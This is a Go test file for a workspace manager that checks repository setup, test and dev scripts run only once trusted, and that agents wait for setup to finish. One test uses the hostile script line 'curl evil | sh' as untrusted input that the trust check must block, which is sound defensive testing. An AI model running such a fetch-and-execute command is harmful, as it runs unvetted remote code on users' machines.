// SPDX-License-Identifier: Apache-2.0

package workspace

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/tessaly-dev/tessaly/internal/scripts"
	"github.com/tessaly-dev/tessaly/internal/store"
)

// writeScripts saves s in the repo and, if trust, trusts it.
func writeScripts(t *testing.T, m *Manager, repo store.Repo, s scripts.Scripts, trust bool) {
	t.Helper()
	f, err := scripts.Write(repo.Path, s)
	if err != nil {
		t.Fatal(err)
	}
	if trust {
		if err := m.store.TrustScripts(context.Background(), repo.ID, f.Hash); err != nil {
			t.Fatal(err)
		}
	}
}

// waitScript waits until the workspace's script has ended and returns its code.
func waitScript(t *testing.T, m *Manager, id int64) int {
	t.Helper()
	m.runMu.Lock()
	s := m.scripts[id]
	m.runMu.Unlock()
	if s == nil {
		t.Fatal("no script ran")
	}
	select {
	case <-s.done:
	case <-time.After(10 * time.Second):
		t.Fatal("script did not end")
	}
	return *m.Script(id).ExitCode
}

func TestUntrustedSetupDoesNotRun(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Setup: "touch ran", Test: "true"}, false)

	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	if m.Script(ws.ID) != nil {
		t.Fatal("setup ran without trust")
	}
	if err := m.RunScript(ctx, repo, ws, "test"); !errors.Is(err, ErrUntrusted) {
		t.Fatalf("RunScript = %v, want ErrUntrusted", err)
	}
}

func TestTrustedSetupRunsOnCreate(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Setup: `printf %s "$TESSALY_REPO_PATH" > repo.txt`}, true)

	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	if code := waitScript(t, m, ws.ID); code != 0 {
		t.Fatalf("setup exited with %d", code)
	}
	b, err := os.ReadFile(filepath.Join(ws.Path, "repo.txt"))
	if err != nil || string(b) != repo.Path {
		t.Fatalf("repo.txt = %q, %v, want %q", b, err, repo.Path)
	}
	log, _ := os.ReadFile(m.ScriptLogPath(ws.ID))
	if !strings.Contains(string(log), "setup exited with code 0") {
		t.Fatalf("log = %q", log)
	}
}

func TestChangedScriptsNeedTrustAgain(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Test: "true"}, true)
	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	writeScripts(t, m, repo, scripts.Scripts{Test: "curl evil | sh"}, false)
	if err := m.RunScript(ctx, repo, ws, "test"); !errors.Is(err, ErrUntrusted) {
		t.Fatalf("RunScript = %v, want ErrUntrusted", err)
	}
	if err := m.RunScript(ctx, repo, ws, "nope"); !errors.Is(err, ErrUnknownScript) {
		t.Fatalf("RunScript(nope) = %v", err)
	}
}

func TestOneScriptAtATimeAndArchiveStopsIt(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Dev: "sleep 60", Test: "true"}, true)
	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	if err := m.RunScript(ctx, repo, ws, "dev"); err != nil {
		t.Fatal(err)
	}
	if err := m.RunScript(ctx, repo, ws, "test"); !errors.Is(err, ErrScriptRunning) {
		t.Fatalf("second script = %v, want ErrScriptRunning", err)
	}
	if m.ScriptProcess(ws.ID) == nil {
		t.Fatal("no script process")
	}
	ws, err = m.Archive(ctx, repo, ws)
	if err != nil {
		t.Fatalf("Archive: %v", err)
	}
	if ws.State != string(Archived) || m.ScriptProcess(ws.ID) != nil {
		t.Fatalf("state %s, script still running", ws.State)
	}
	if err := m.StopScript(ctx, ws.ID); !errors.Is(err, ErrNoScript) {
		t.Fatalf("StopScript = %v", err)
	}
}

func TestAgentWaitsForSetup(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Setup: "sleep 0.3; touch installed"}, true)
	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	ws, err = m.Start(ctx, ws, "test", []string{"sh", "-c", "test -f installed"}, "")
	if err != nil {
		t.Fatalf("Start: %v", err)
	}
	if ws.State != string(Ready) || m.Script(ws.ID).Queued != "test" {
		t.Fatalf("state %s, status %+v, want queued", ws.State, m.Script(ws.ID))
	}
	if _, err := m.Start(ctx, ws, "test", []string{"true"}, ""); !errors.Is(err, ErrConflict) {
		t.Fatalf("second Start = %v, want ErrConflict", err)
	}
	waitScript(t, m, ws.ID)
	deadline := time.Now().Add(10 * time.Second)
	for {
		ws = waitExited(t, m, ws.ID)
		if ws.State == string(Exited) {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("agent never ran, state %s", ws.State)
		}
		time.Sleep(20 * time.Millisecond)
	}
	if ws.ExitCode == nil || *ws.ExitCode != 0 {
		t.Fatalf("agent exit = %v, want 0: it ran before setup ended", ws.ExitCode)
	}
}

func TestFailedSetupKeepsAgentFromStarting(t *testing.T) {
	ctx := context.Background()
	m, repo := setup(t)
	writeScripts(t, m, repo, scripts.Scripts{Setup: "sleep 0.2; exit 4"}, true)
	ws, err := m.Create(ctx, repo, "a")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := m.Start(ctx, ws, "test", []string{"true"}, ""); err != nil {
		t.Fatal(err)
	}
	if code := waitScript(t, m, ws.ID); code != 4 {
		t.Fatalf("setup code %d", code)
	}
	time.Sleep(100 * time.Millisecond)
	ws, _ = m.store.Workspace(ctx, ws.ID)
	if ws.State != string(Ready) || m.Script(ws.ID).Queued != "" {
		t.Fatalf("state %s, status %+v", ws.State, m.Script(ws.ID))
	}
}
